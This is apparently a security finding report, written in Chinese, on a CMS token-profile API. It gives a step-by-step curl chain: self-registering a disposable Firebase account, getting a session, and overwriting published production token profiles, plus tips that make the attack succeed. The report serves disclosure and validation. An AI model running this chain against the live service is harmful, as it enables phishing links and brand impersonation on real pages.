# cms.<apex> /api/v2/tokens/{chain}%3A{addr}：任意自注册会话可整条覆盖已发布 token 档案

## 结论
`/api/v2/tokens/:id` 的更新面只校验一道：**Any-mail 自助注册后换来的 Auth.js 会话**。
无角色位、无邮箱域白名单、无「resource ↔ owner」归属校验、无审核态门禁。

- `POST /api/v2/tokens/<chainId>%3A<address>`（**全量 schema**）→ **200**，profile 被整条覆盖，
  立即在公开 API（`api.<apex>/token-profiles/latest/v1`）与主站 pair 页 / marketplace 生效。
- 覆盖字段：`name` / `description` / `links`（`icon` / `header` 在实测量未变，需按实际 schema 给）。

定性：无授权模型的认证写面（BFLA / 访问控制验证），落在**已发布生产档案**上，
可做钓鱼外链替换与品牌冒用 → 内容完整性破坏（Medium）。

## 与既有条目的关系（重要修正）
同目标条目 `id=34997`（code `dexscreener-cms-apiv2-tokens-delete-lowpriv-session-no-role`）覆盖的是
**DELETE** 原语，并把「POST 全 400 空体 → 无 create/update 面」写成阴性结论。
本条目修正该结论：**POST 有更新面，但要求全量 schema**。
只用 `{"name":"..."}` 这类残缺体会回 400（看起来像"没接口"），补齐
`type/chainId/name/symbol/address/description` 才返回 200。
两条是同一根因的两个原语：DELETE 删除不可恢复，POST 覆盖可逆（能完整恢复）。

## 前置条件
1. `cms.<apex>` 可达；`/api` 前缀被边缘（Cloudflare Access）豁免，直源站 Express API。
2. 应用为 React Router v7 / Remix（`.data` 后缀可取单路由数据，`x-remix-response: yes`）。
3. **直连出网**：平台代理对该站常 TLS EOF，必须 `--noproxy '*'`（Requests 用 `trust_env=False` / `proxies={'http':None,'https':None}`）。
4. 一个可弃邮箱（Firebase 开放注册，`email_verified=false` 亦接受）。
5. 目标 id：已发布 token 档案的 `<chainId>:<tokenAddress>`（可先从 `/api/v2/tokens` 列表取）。

## 完整链路

### 0) 未认证取 Firebase Web API Key（既知面）
```bash
curl -sS --noproxy '*' -D- 'https://cms.<apex>/Api/<任意>.data'
```
实测：HTTP 404，但 `x-remix-response: yes`，turbo-stream body 中回显 root loader env：
`"DS_CMS_FIREBASE_API_KEY","<REDACTED_FIREBASE_API_KEY>"`
（key 每次现取，不要写死；Firebase Web API Key 本身是客户端公开值，门在应用层。）

### 1) Firebase Identity Toolkit 自助注册
```http
POST /v1/accounts:signUp?key=<REDACTED_FIREBASE_API_KEY> HTTP/1.1
Host: identitytoolkit.googleapis.com
Content-Type: application/json

{"email":"<REDACTED>","password":"<REDACTED>","returnSecureToken":true}
```
实测：200 `{"idToken":"eyJ...","localId":"..."}`，无需邮箱验证。

### 2) 换 CMS 会话（Auth.js credentials provider，无 allowlist / 无角色校验）
```bash
CSRF=$(curl -sS --noproxy '*' -c cj 'https://cms.<apex>/api/auth/csrf' | jq -r .csrfToken)
curl -sS -i --noproxy '*' -b cj -c cj -X POST \
  --data-urlencode "csrfToken=$CSRF" \
  --data-urlencode "email=<REDACTED>" --data-urlencode "password=<REDACTED>" \
  --data-urlencode "callbackUrl=https://cms.<apex>/" \
  'https://cms.<apex>/api/auth/callback/credentials'
# → 302 Location: https://cms.<apex>/ ; Set-Cookie: authjs.session-token=...
curl -sS --noproxy '*' -b cj 'https://cms.<apex>/api/auth/session'
# → 200 {"user":{"email":"<REDACTED>","firebaseUID":"..."}}
```

### 3) 快照（覆盖前必做，用于回滚与证据）
```bash
curl -sS --noproxy '*' -b cj 'https://cms.<apex>/api/v2/tokens/<chain>%3A<address>' -o t_a.json
```

### 4) 单发覆盖（**全量 schema 是成功关键**）
```bash
curl -sS -i --noproxy '*' -b cj -X POST \
  'https://cms.<apex>/api/v2/tokens/<chain>%3A<address>' \
  -H 'Content-Type: application/json' \
  -d '{"type":"profile","chainId":"<chain>","name":"<probe-name>","symbol":"<SYM>","address":"<address>","description":"<probe-desc>"}'
# → 200 {"id":"<chain>:<addr>","name":"<probe-name>","description":"<probe-desc>",...}
```
注意：`address` 与 URL 中的地址必须匹配，冒号编码为 `%3A`。

### 5) 三重回读（证明"公开生效"而不是只写库）
```bash
curl -sS --noproxy '*' -b cj 'https://cms.<apex>/api/v2/tokens/<chain>%3A<address>' | jq '.name,.description'
curl -sS --noproxy '*' 'https://api.<apex>/token-profiles/latest/v1' | jq '.pairs[]? // .[]'   # 新 description 出现
# 主站 profile 页 / marketplace 渲染确认（headless 浏览器只用于渲染验证）
```

### 6) 恢复（可逆性验证）
把第 3 步快照里的 `name/description/links` 原样回填同一 POST → 200，
再 GET 读回，与 `t_a.json` **逐字段一致**（实测 links/icon/header 未变）。

## 判据与阴性对照
| 动作 | 结果 | 说明 |
|---|---|---|
| 持低权会话 POST 全量 schema 到真实已发布 id | 200 | 覆盖成立 |
| GET 同 URL 读回 | 新值 | 写入真实落库 |
| 公开 `token-profiles/latest/v1` | 新 description | 已突破审核、对外可见 |
| 用快照体回写 | 200 + 逐字段一致 | 真覆盖且可逆（非只读回显） |
| POST 同 id 仅 `{"name":"..."}` | 400 | **全量 schema 校验**：残缺体 400 ≠ 无接口 |
| POST `/api/tokens/<id>`（v1） | 500 | 旧版本端点不适用 |
| PATCH / PUT 同 id | 404 | 只有 POST 这一条更新路径 |
| 匿名 POST / 无会话 | 401 | 必须有该自注册会话 |
| DELETE 同 id（另见 id=34997） | 204 + 回读 404 | 同根因的破坏性原语 |

## 影响面
- 任意匿名者（一个可弃邮箱）即可改写/替换任意项目方已发布资料：名称、描述、外链。
- 在 pair 页与 marketplace 展示面造成**钓鱼跳转与品牌冒用**（把 links 换成攻击者站点）。
- 与「v1 待审记录 POST 可改评审状态」机制同源，但本条端点是**已发布全量覆盖**，无需审核环节。

## 失败 / 误判的常见原因
1. **走平台代理** → TLS EOF 或改写响应，结论全错；一律 `--noproxy '*'`。
2. **只带部分字段**（如只有 `name`）→ 400，被误判成"没有更新面"。必须全量 schema。
3. profile id 未做 `%3A` 编码 → 404。
4. 没带 `authjs.session-token` → 401，容易误判成端点不存在。
5. 只看到 200 就收工：必须做「同 URL GET + 公开 API + 展示面」三重回读。
6. 用 PATCH/PUT 或 v1 `/api/tokens/` → 404/500，误以为路线不通。

## 操作红线
这是对**生产公开数据**的写操作：先确认授权范围；一次只改一条可控档案；
改前落盘完整 JSON 快照，改后立即回读、并**马上用快照恢复**；
不要批量、不要碰与验证无关的项目方档案、不要写入违法/误导性外链。